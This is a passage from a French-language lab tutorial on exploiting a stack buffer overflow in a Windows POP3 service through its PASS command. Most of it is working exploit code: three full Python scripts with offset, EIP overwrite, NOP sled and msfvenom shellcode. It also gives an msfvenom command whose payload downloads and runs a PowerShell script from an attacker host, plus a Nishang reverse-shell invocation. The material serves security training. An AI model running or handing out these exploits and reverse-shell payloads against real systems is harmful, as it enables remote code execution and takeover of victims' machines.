b"\x22\x5a\x84\x97\x86\x11\x29\xc3\xba\x78\x26\x20\xf7\x82"
b"\xb6\x2e\x80\xf1\x84\xf1\x3a\x9d\xa4\x7a\xe5\x5a\xca\x50"
b"\x51\xf4\x35\x5b\xa2\xdd\xf1\x0f\xf2\x75\xd3\x2f\x99\x85"
b"\xdc\xe5\x0e\xd5\x72\x56\xef\x85\x32\x06\x87\xcf\xbc\x79"
b"\xb7\xf0\x16\x12\x52\x0b\xf1\xdd\x0b\x54\x81\xb6\x49\x5a"
b"\x80\xfd\xc7\xbc\xe8\x11\x8e\x17\x85\x88\x8b\xe3\x34\x54"
b"\x06\x8e\x77\xde\xa5\x6f\x39\x17\xc3\x63\xae\xd7\x9e\xd9"
b"\x79\xe7\x34\x75\xe5\x7a\xd3\x85\x60\x67\x4c\xd2\x25\x59"
b"\x85\xb6\xdb\xc0\x3f\xa4\x21\x94\x78\x6c\xfe\x65\x86\x6d"
b"\x73\xd1\xac\x7d\x4d\xda\xe8\x29\x01\x8d\xa6\x87\xe7\x67"
b"\x09\x71\xbe\xd4\xc3\x15\x47\x17\xd4\x63\x48\x72\xa2\x8b"
b"\xf9\x2b\xf3\xb4\x36\xbc\xf3\xcd\x2a\x5c\xfb\x04\xef\x7c"
b"\x1e\x8c\x1a\x15\x87\x45\xa7\x78\x38\xb0\xe4\x84\xbb\x30"
b"\x95\x72\xa3\x31\x90\x3f\x63\xaa\xe8\x50\x06\xcc\x5f\x50"
b"\x03")

payload = before_eip + eip + shellcode
def exploit():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip_address, port))
    banner = s.recv(1024)
    s.send(b"USER jordan" + b'\r\n')
    response = s.recv(1024)
    s.send(b"PASS " + payload + b' \r\n')
    s.close()

if __name__ == '__main__':
    exploit()
```

* Maintenant, notre EIP a été changé et il suffirait de faire un "step into" :

<figure><img src="../../../.gitbook/assets/Pasted image 20231219004019.png" alt=""><figcaption></figcaption></figure>

* Maintenant, si nous faisons un suivi du dump de l'ESP, le code shell serait représenté :

<figure><img src="../../../.gitbook/assets/Pasted image 20231219004316.png" alt=""><figcaption></figcaption></figure>

## Utilisation de NOPs, déplacements de la pile et interprétation du Shellcode pour obtenir une RCE (exécution de code à distance).

* Il ne nous l'interprète pas :

<figure><img src="../../../.gitbook/assets/Pasted image 20231219010229.png" alt=""><figcaption></figcaption></figure>

* Nous allons modifier le script en ajoutant ce NOP de la manière suivante :

<figure><img src="../../../.gitbook/assets/Pasted image 20231219010636.png" alt=""><figcaption></figcaption></figure>

* Voici le script final :

```python
#!/usr/bin/python3
from struct import pack
import socket 
import sys 

ip_address = "192.168.71.139"
port = 110
offset = 4654

before_eip = b"A" * offset 
eip = pack("<L", 0x5f4c4d13)

shellcode = (b"\xba\xb8\x9f\x1f\xa0\xdd\xc3\xd9\x74\x24\xf4\x5f\x31\xc9"
b"\xb1\x52\x83\xc7\x04\x31\x57\x0e\x03\xef\x91\xfd\x55\xf3"
b"\x46\x83\x96\x0b\x97\xe4\x1f\xee\xa6\x24\x7b\x7b\x98\x94"
b"\x0f\x29\x15\x5e\x5d\xd9\xae\x12\x4a\xee\x07\x98\xac\xc1"
b"\x98\xb1\x8d\x40\x1b\xc8\xc1\xa2\x22\x03\x14\xa3\x63\x7e"
b"\xd5\xf1\x3c\xf4\x48\xe5\x49\x40\x51\x8e\x02\x44\xd1\x73"
b"\xd2\x67\xf0\x22\x68\x3e\xd2\xc5\xbd\x4a\x5b\xdd\xa2\x77"
b"\x15\x56\x10\x03\xa4\xbe\x68\xec\x0b\xff\x44\x1f\x55\x38"
b"\x62\xc0\x20\x30\x90\x7d\x33\x87\xea\x59\xb6\x13\x4c\x29"
b"\x60\xff\x6c\xfe\xf7\x74\x62\x4b\x73\xd2\x67\x4a\x50\x69"
b"\x93\xc7\x57\xbd\x15\x93\x73\x19\x7d\x47\x1d\x38\xdb\x26"
b"\x22\x5a\x84\x97\x86\x11\x29\xc3\xba\x78\x26\x20\xf7\x82"
b"\xb6\x2e\x80\xf1\x84\xf1\x3a\x9d\xa4\x7a\xe5\x5a\xca\x50"
b"\x51\xf4\x35\x5b\xa2\xdd\xf1\x0f\xf2\x75\xd3\x2f\x99\x85"
b"\xdc\xe5\x0e\xd5\x72\x56\xef\x85\x32\x06\x87\xcf\xbc\x79"
b"\xb7\xf0\x16\x12\x52\x0b\xf1\xdd\x0b\x54\x81\xb6\x49\x5a"
b"\x80\xfd\xc7\xbc\xe8\x11\x8e\x17\x85\x88\x8b\xe3\x34\x54"
b"\x06\x8e\x77\xde\xa5\x6f\x39\x17\xc3\x63\xae\xd7\x9e\xd9"
b"\x79\xe7\x34\x75\xe5\x7a\xd3\x85\x60\x67\x4c\xd2\x25\x59"
b"\x85\xb6\xdb\xc0\x3f\xa4\x21\x94\x78\x6c\xfe\x65\x86\x6d"
b"\x73\xd1\xac\x7d\x4d\xda\xe8\x29\x01\x8d\xa6\x87\xe7\x67"
b"\x09\x71\xbe\xd4\xc3\x15\x47\x17\xd4\x63\x48\x72\xa2\x8b"
b"\xf9\x2b\xf3\xb4\x36\xbc\xf3\xcd\x2a\x5c\xfb\x04\xef\x7c"
b"\x1e\x8c\x1a\x15\x87\x45\xa7\x78\x38\xb0\xe4\x84\xbb\x30"
b"\x95\x72\xa3\x31\x90\x3f\x63\xaa\xe8\x50\x06\xcc\x5f\x50"
b"\x03")

payload = before_eip + eip + b"\x90"*16 + shellcode
def exploit():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip_address, port))
    banner = s.recv(1024)
    s.send(b"USER jordan" + b'\r\n')
    response = s.recv(1024)
    s.send(b"PASS " + payload + b' \r\n')
    s.close()

if __name__ == '__main__':
    exploit()
```

* Si nous le refaisons, il l'interprète parfaitement :

<figure><img src="../../../.gitbook/assets/Pasted image 20231219010940.png" alt=""><figcaption></figcaption></figure>

## Modification du Shellcode pour contrôler la commande que vous souhaitez exécuter:

{% hint style="success" %}
En complément des charges utiles utilisées précédemment, il est possible d'exploiter des charges utiles telles que "windows/exec" pour incorporer directement la commande à exécuter dans la variable CMD de la charge utile. Cette approche permet la création d'un nouveau shellcode qui, lors de son interprétation, exécute directement l'instruction souhaitée. Le payload "windows/exec" de Metasploit autorise l'exécution d'une commande arbitraire sur la machine cible, nécessitant la spécification de la commande à travers la variable CMD. Lors de la génération du shellcode via msfvenom, le paramètre "-p windows/exec CMD=\<commande>" sert à préciser la commande à exécuter. Après la génération du shellcode avec la commande désirée, la technique de dépassement de tampon peut être employée pour substituer le registre EIP, dirigeant ainsi le flux du programme vers le shellcode. Lors de l'interprétation du shellcode, la commande spécifiée dans la variable CMD sera alors exécutée directement.
{% endhint %}

* Téléchargez ce [script ](https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1)et nommez-le PS.ps1

Ajoutez ceci à la fin du script : `PS > Invoke-PowerShellTcp -Reverse -IPAddress 192.168.71.128 -Port 443`

* Générez le code shell :

```bash
msfvenom -p windows/exec CMD="powershell IEX(New-Object Net.WebClient).downloadString('http://192.168.71.128/PS.ps1')" --platform windows -a x86 -f c -e x86/shikata_ga_nai -b '\x00\x0a\x0d' EXITFUNC=thread
```

<figure><img src="../../../.gitbook/assets/Pasted image 20231220181646.png" alt=""><figcaption></figcaption></figure>

* Voici le nouveau script :

```python
#!/usr/bin/python3
from struct import pack
import socket 
import sys 

ip_address = "192.168.71.139"
port = 110
offset = 4654

before_eip = b"A" * offset 
eip = pack("<L", 0x5f4c4d13)

shellcode = (b"\xdb\xd5\xd9\x74\x24\xf4\xbe\x01\x70\x12\xf1\x5a\x2b\xc9"
b"\xb1\x45\x83\xc2\x04\x31\x72\x13\x03\x73\x63\xf0\x04\x8f"
b"\x6b\x76\xe6\x6f\x6c\x17\x6e\x8a\x5d\x17\x14\xdf\xce\xa7"
b"\x5e\x8d\xe2\x4c\x32\x25\x70\x20\x9b\x4a\x31\x8f\xfd\x65"
b"\xc2\xbc\x3e\xe4\x40\xbf\x12\xc6\x79\x70\x67\x07\xbd\x6d"
b"\x8a\x55\x16\xf9\x39\x49\x13\xb7\x81\xe2\x6f\x59\x82\x17"
b"\x27\x58\xa3\x86\x33\x03\x63\x29\x97\x3f\x2a\x31\xf4\x7a"
b"\xe4\xca\xce\xf1\xf7\x1a\x1f\xf9\x54\x63\xaf\x08\xa4\xa4"
b"\x08\xf3\xd3\xdc\x6a\x8e\xe3\x1b\x10\x54\x61\xbf\xb2\x1f"
b"\xd1\x1b\x42\xf3\x84\xe8\x48\xb8\xc3\xb6\x4c\x3f\x07\xcd"
b"\x69\xb4\xa6\x01\xf8\x8e\x8c\x85\xa0\x55\xac\x9c\x0c\x3b"
b"\xd1\xfe\xee\xe4\x77\x75\x02\xf0\x05\xd4\x49\x07\x9b\x63"
b"\x3f\x07\xa3\x6b\x10\x60\x92\xe0\xff\xf7\x2b\x23\x44\x17"
b"\xce\xe1\xb1\xb0\x57\x60\x78\xdd\x67\x5f\xbf\xd8\xeb\x55"
b"\x40\x1f\xf3\x1c\x45\x5b\xb3\xcd\x37\xf4\x56\xf1\xe4\xf5"
b"\x72\x81\x65\x7d\x18\x13\x09\xe9\x87\xbf\x81\xc9\x0e\x7a"
b"\x02\x22\xdf\xe1\xc5\x1f\x90\x8b\x43\x05\x4d\x3f\xb4\x8b"
b"\xf4\xcb\x9a\x44\x92\x51\xa0\x06\x35\xf0\x48\xa3\xec\xd4"
b"\xf0\x24\x98\x46\x95\xd5\x07\xf2\x36\x5e\xba\x93\xd6\xf9"
b"\x12\x44\x4f\x72\x17\xfa\xb5\x55\xf8\xcb\xf0\x9b\x28\x1a"
b"\x35\xe4\x1a\x6b\x08\x3a\x52\xa1\x52\x6d\xc4\x96\x8c\x01"
b"\x97\x29\xf6\xc8\x57")

payload = before_eip + eip + b"\x83\xEC\x10" + shellcode
def exploit():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ip_address, port))
    banner = s.recv(1024)
    s.send(b"USER jordan" + b'\r\n')
    response = s.recv(1024)
    s.send(b"PASS " + payload + b' \r\n')
    s.close()

if __name__ == '__main__':
    exploit()
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/Pasted image 20231220190040.png" alt="" width="563"><figcaption></figcaption></figure></div>
